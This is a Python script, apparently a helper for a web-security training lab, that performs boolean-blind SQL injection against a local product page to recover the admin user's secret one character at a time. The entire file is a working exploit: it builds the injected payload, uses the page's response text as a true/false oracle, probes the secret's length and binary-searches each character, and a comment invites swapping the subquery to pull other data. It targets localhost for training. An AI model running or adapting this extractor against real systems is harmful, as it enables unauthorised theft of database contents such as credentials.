#!/usr/bin/env python3
"""
Boolean-blind extraction helper for WEB-200 Module 06, Exercise 4.

Recovers users.secret of 'admin' from the MySQL blind sink
(http://localhost:8081/product.php?id=) one character at a time, using the
"Product available" / "No such product" response as a true/false oracle and a
binary search over each character's ASCII code.

Run only against your own local lab containers.

    python3 blind_extract.py
"""
import sys
import urllib.parse
import urllib.request

BASE = "http://localhost:8081/product.php"
# The sub-SELECT whose output we extract. Swap this to target other data.
SUBQ = "(SELECT secret FROM users WHERE username='admin')"
TRUE_MARKER = "Product available"


def oracle(condition: str) -> bool:
    """Return True if the injected boolean CONDITION is true."""
    payload = f"1' AND {condition}-- -"
    url = BASE + "?" + urllib.parse.urlencode({"id": payload})
    with urllib.request.urlopen(url, timeout=10) as r:
        return TRUE_MARKER in r.read().decode("utf-8", "replace")


def length() -> int:
    # Linear probe is fine for short secrets; binary-search if you prefer.
    for n in range(1, 101):
        if oracle(f"LENGTH({SUBQ})={n}"):
            return n
    raise RuntimeError("length not found within 100 chars")


def char_at(pos: int) -> str:
    lo, hi = 32, 126  # printable ASCII range
    while lo < hi:
        mid = (lo + hi) // 2
        if oracle(f"ASCII(SUBSTRING({SUBQ},{pos},1))>{mid}"):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)


def main() -> int:
    n = length()
    print(f"[+] secret length = {n}")
    out = []
    for pos in range(1, n + 1):
        c = char_at(pos)
        out.append(c)
        sys.stdout.write(c)
        sys.stdout.flush()
    print(f"\n[+] recovered: {''.join(out)}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
